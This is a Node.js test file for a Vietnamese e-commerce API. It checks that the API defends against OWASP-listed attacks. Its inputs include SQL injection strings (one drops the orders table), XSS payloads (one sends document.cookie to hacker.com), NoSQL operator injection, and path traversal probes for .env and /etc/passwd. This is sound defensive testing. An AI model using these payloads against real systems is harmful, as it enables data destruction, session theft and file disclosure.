import { test, before, beforeEach, after } from 'node:test';
import assert from 'node:assert/strict';
import request from 'supertest';
import { app, setup, resetDb, teardown, loginAs, createUser, createProduct, addToCart, placeOrder, orderBody } from './helpers.js';
import { Product } from '../src/models/Product.js';
import { Order } from '../src/models/Order.js';
import { Review } from '../src/models/Review.js';

before(setup);
beforeEach(resetDb);
after(teardown);

test('[OWASP A05 - Cấu hình bảo mật] Security Headers: Helmet bật đầy đủ HTTP header bảo vệ trên response', async () => {
  const res = await request(app).get('/api/categories');
  assert.equal(res.status, 200);
  assert.equal(res.headers['x-content-type-options'], 'nosniff');
  assert.ok(res.headers['x-frame-options']);
});

test('[OWASP A02/A07 - Cookie phiên] Cookie đăng nhập đặt HttpOnly, SameSite=Lax, Path=/ chống XSS & CSRF', async () => {
  const u = await createUser();
  const res = await request(app).post('/api/auth/login').send({ email: u.email, password: u.password });
  assert.equal(res.status, 200);
  const cookieHeader = res.headers['set-cookie'];
  assert.ok(cookieHeader && cookieHeader.length > 0, 'Set-Cookie header should be present');
  const tokenCookie = cookieHeader.find((c) => c.startsWith('token='));
  assert.ok(tokenCookie, 'token cookie should be set');
  assert.match(tokenCookie, /HttpOnly/i, 'Cookie must have HttpOnly flag');
  assert.match(tokenCookie, /SameSite=Lax/i, 'Cookie must have SameSite=Lax');
  assert.match(tokenCookie, /Path=\//i, 'Cookie must have Path=/');
});

test('[OWASP A03 - SQL Injection] Form đặt hàng chặn payload SQLi trong họ tên (fullName)', async () => {
  const { agent, user } = await loginAs();
  const p = await createProduct({ price: 100_000, stock: 10 });
  await addToCart(user._id, [[p, 1]]);

  const res = await agent.post('/api/orders').send(
    orderBody({
      shippingAddress: {
        fullName: "Admin' OR '1'='1",
        phone: '0901234567',
        address: '123 Đường Nguyễn Trãi, Quận 1',
      },
    }),
  );
  assert.equal(res.status, 400);
  assert.equal(res.body.code, 'VALIDATION');
  assert.ok(res.body.fieldErrors.shippingAddress);
});

test('[OWASP A03 - SQL Injection] Form đặt hàng chặn payload SQLi trong số điện thoại (phone)', async () => {
  const { agent, user } = await loginAs();
  const p = await createProduct({ price: 100_000, stock: 10 });
  await addToCart(user._id, [[p, 1]]);

  const res = await agent.post('/api/orders').send(
    orderBody({
      shippingAddress: {
        fullName: 'Nguyễn Văn An',
        phone: "' UNION SELECT 1,2,3--",
        address: '123 Đường Nguyễn Trãi, Quận 1',
      },
    }),
  );
  assert.equal(res.status, 400);
  assert.equal(res.body.code, 'VALIDATION');
  assert.ok(res.body.fieldErrors.shippingAddress);
});

test('[OWASP A03 - SQL Injection] Form đặt hàng chặn payload SQLi trong mã giảm giá (promotionCode)', async () => {
  const { agent, user } = await loginAs();
  const p = await createProduct({ price: 100_000, stock: 10 });
  await addToCart(user._id, [[p, 1]]);

  const res = await agent.post('/api/orders').send(
    orderBody({
      promotionCode: "PROMO'; DROP TABLE orders;--",
    }),
  );
  assert.equal(res.status, 400);
  assert.equal(res.body.code, 'VALIDATION');
  assert.ok(res.body.fieldErrors.promotionCode);
});

test('[OWASP A03 - SQL Injection] API kiểm tra voucher chặn payload SQLi', async () => {
  const { agent } = await loginAs();
  const res = await agent.post('/api/promotions/validate').send({
    code: "WELCOME' OR '1'='1",
  });
  assert.equal(res.status, 400);
  assert.equal(res.body.code, 'VALIDATION');
  assert.ok(res.body.fieldErrors.code);
});

test('[OWASP A03 - XSS] Form đặt hàng chặn thẻ HTML/script trong họ tên và địa chỉ', async () => {
  const { agent, user } = await loginAs();
  const p = await createProduct({ price: 100_000, stock: 10 });
  await addToCart(user._id, [[p, 1]]);

  const resName = await agent.post('/api/orders').send(
    orderBody({
      shippingAddress: {
        fullName: '<script>alert(1)</script>',
        phone: '0901234567',
        address: '123 Đường Nguyễn Trãi, Quận 1',
      },
    }),
  );
  assert.equal(resName.status, 400);
  assert.equal(resName.body.code, 'VALIDATION');

  const resAddr = await agent.post('/api/orders').send(
    orderBody({
      shippingAddress: {
        fullName: 'Nguyễn Văn An',
        phone: '0901234567',
        address: '<img src=x onerror=alert(document.cookie)>',
      },
    }),
  );
  assert.equal(resAddr.status, 400);
  assert.equal(resAddr.body.code, 'VALIDATION');
});

test('[OWASP A03 - Stored XSS] Bình luận đánh giá lọc sạch thẻ <script> trước khi lưu DB', async () => {
  const { agent, user } = await loginAs();
  const p = await createProduct();
  const order = await placeOrder(user, [[p, 1]]);
  await Order.updateOne({ _id: order._id }, { status: 'delivered', deliveredAt: new Date() });

  const res = await agent.post(`/api/products/${p._id}/reviews`).send({
    rating: 5,
    comment: 'Tuyệt vời! <script>fetch("http://hacker.com?c="+document.cookie)</script> Máy rất mượt.',
  });
  assert.equal(res.status, 201);
  assert.ok(!res.body.comment.includes('<script>'), 'Script tag should be stripped from response');
  assert.ok(res.body.comment.includes('Máy rất mượt'));

  const saved = await Review.findById(res.body._id);
  assert.ok(!saved.comment.includes('<script>'), 'Script tag must not be stored in DB');
});

test('[OWASP A03 - NoSQL Injection] Lọc bỏ toán tử $ ($gt, $ne...) trong body và query', async () => {
  const { agent, user } = await loginAs();
  const p = await createProduct({ price: 100_000, stock: 10 });
  await addToCart(user._id, [[p, 1]]);

  // Attempt NoSQL object injection in place of string
  const res = await agent.post('/api/orders').send({
    requestKey: `key-${Math.random().toString(36).slice(2)}`,
    paymentMethod: 'cod',
    shippingAddress: {
      fullName: { $gt: '' },
      phone: '0901234567',
      address: '123 Đường Lê Lợi, Quận 1',
    },
  });
  assert.equal(res.status, 400);
});

test('[OWASP A01/A05 - Path Traversal & LFI] Chặn leo thư mục (../, %2e%2e, /etc/passwd, null-byte)', async () => {
  // Test path traversal attempt on images
  const res1 = await request(app).get('/api/images/../../.env');
  assert.equal(res1.status, 400);
  assert.equal(res1.body.code, 'MALICIOUS_REQUEST');

  // Test encoded directory traversal
  const res2 = await request(app).get('/api/images/%2e%2e%2f%2e%2e%2fconfig.js');
  assert.equal(res2.status, 400);
  assert.equal(res2.body.code, 'MALICIOUS_REQUEST');

  // Test sensitive file probing in query
  const res3 = await request(app).get('/api/products?q=../../../../etc/passwd');
  assert.equal(res3.status, 400);
  assert.equal(res3.body.code, 'MALICIOUS_REQUEST');

  // Test null-byte injection
  const res4 = await request(app).get('/api/products?cat=%00.env');
  assert.equal(res4.status, 400);
  assert.equal(res4.body.code, 'MALICIOUS_REQUEST');

  // Normal query with ellipsis should pass without false positive
  const resSafe = await request(app).get('/api/products?q=samsung...');
  assert.equal(resSafe.status, 200);
});

test('[OWASP A04 - Thiết kế an toàn] Chống sửa số lượng giỏ hàng (âm, 0, thập phân, vượt quá 99)', async () => {
  const { agent } = await loginAs();
  const p = await createProduct({ stock: 20 });

  // Negative quantity
  const resNegative = await agent.post('/api/cart/items').send({ productId: String(p._id), quantity: -1 });
  assert.equal(resNegative.status, 400);

  // Zero quantity
  const resZero = await agent.post('/api/cart/items').send({ productId: String(p._id), quantity: 0 });
  assert.equal(resZero.status, 400);

  // Floating point quantity
  const resFloat = await agent.post('/api/cart/items').send({ productId: String(p._id), quantity: 2.5 });
  assert.equal(resFloat.status, 400);

  // Excessive quantity (> 99)
  const resTooLarge = await agent.post('/api/cart/items').send({ productId: String(p._id), quantity: 100 });
  assert.equal(resTooLarge.status, 400);
});

test('[OWASP A03 - NoSQL Injection] Express 5 mongoSanitize giữ sạch req.query và không chặn nhầm ký tự %', async () => {
  // 1. Literal '%' in review comment must NOT trigger false positive in pathTraversalGuard
  const { agent, user } = await loginAs();
  const p = await createProduct();
  const order = await placeOrder(user, [[p, 1]]);
  await Order.updateOne({ _id: order._id }, { status: 'delivered', deliveredAt: new Date() });

  const reviewRes = await agent.post(`/api/products/${p._id}/reviews`).send({
    rating: 5,
    comment: 'Giảm giá 50%, pin trâu 100% chính hãng!',
  });
  assert.equal(reviewRes.status, 201);
  assert.equal(reviewRes.body.comment, 'Giảm giá 50%, pin trâu 100% chính hãng!');

  // 2. Express 5 req.query getter must actually return sanitized keys to downstream handlers
  const express = (await import('express')).default;
  const { express5MongoSanitize } = await import('../src/middleware/mongoSanitize.js');
  const mini = express();
  mini.use(express5MongoSanitize());
  mini.get('/echo', (req, res) => res.json({ keys: Object.keys(req.query), query: req.query }));
  const qRes = await request(mini).get('/echo?q=iphone&$gt=100');
  assert.equal(qRes.status, 200);
  assert.deepEqual(qRes.body.keys, ['q']);
  assert.equal(qRes.body.query.$gt, undefined);
});

// Kiểm tra giới hạn JSON độc lập với multipart.
test('JSON lớn hơn 100kb trả 413', async () => {
  await request(app).post('/api/auth/register').send({ fullName: 'a'.repeat(102400) }).expect(413);
});

// Kiểm tra dữ liệu đã làm sạch và cập nhật từng phần.
test('Danh mục và sản phẩm lọc thẻ, giữ nội dung không cập nhật', async () => {
  const { agent } = await loginAs({ role: 'admin' });
  const category = await agent.post('/api/categories').send({ name: '<i>Máy tính</i>' }).expect(201);
  assert.equal(category.body.name, 'Máy tính');
  const categoryPath = '/api/categories/' + category.body._id;
  await agent.put(categoryPath).send({ name: '<i></i>' }).expect(400);
  const changed = await agent.put(categoryPath).send({ name: '<b>Điện thoại</b>' }).expect(200);
  assert.equal(changed.body.name, 'Điện thoại');

  // Tạo sản phẩm với cả hai loại URL.
  const data = {
    name: '<b>Máy A</b>', brand: '<i>Hãng A</i>', description: '<p>Mô tả</p>',
    categoryId: category.body._id, price: 100, stock: 1,
    image: '/api/images/' + category.body._id, images: ['http://example.com/a', 'https://example.com/b'],
  };
  await agent.post('/api/products').send({ ...data, image: 'data:text/plain,a' }).expect(400);
  const created = await agent.post('/api/products').send(data).expect(201);
  const path = '/api/products/' + created.body._id;

  // Loại dữ liệu không hợp lệ trước khi ghi.
  for (const patch of [
    { name: '<i></i>' }, { brand: '<i></i>' }, { image: 'javascript:void(0)' },
    { image: 'https://user@example.com/photo' },
    { images: [data.image, 'https://:pass@example.com/photo'] },
    { image: '/api/images/bad' }, { images: [data.image, 'ftp://example.com/a'] },
  ]) {
    const bad = await agent.put(path).send(patch).expect(400);
    assert.equal(bad.body.code, 'VALIDATION');
  }

  // Kiểm tra dữ liệu thật sau lần sửa giá.
  await agent.put(path).send({ price: 101 }).expect(200);
  const stored = await Product.findById(created.body._id);
  assert.equal(stored.name, 'Máy A');
  assert.equal(stored.brand, 'Hãng A');
  assert.equal(stored.description, 'Mô tả');
  await agent.put(path).send({ image: null, images: [data.image] }).expect(200);
});
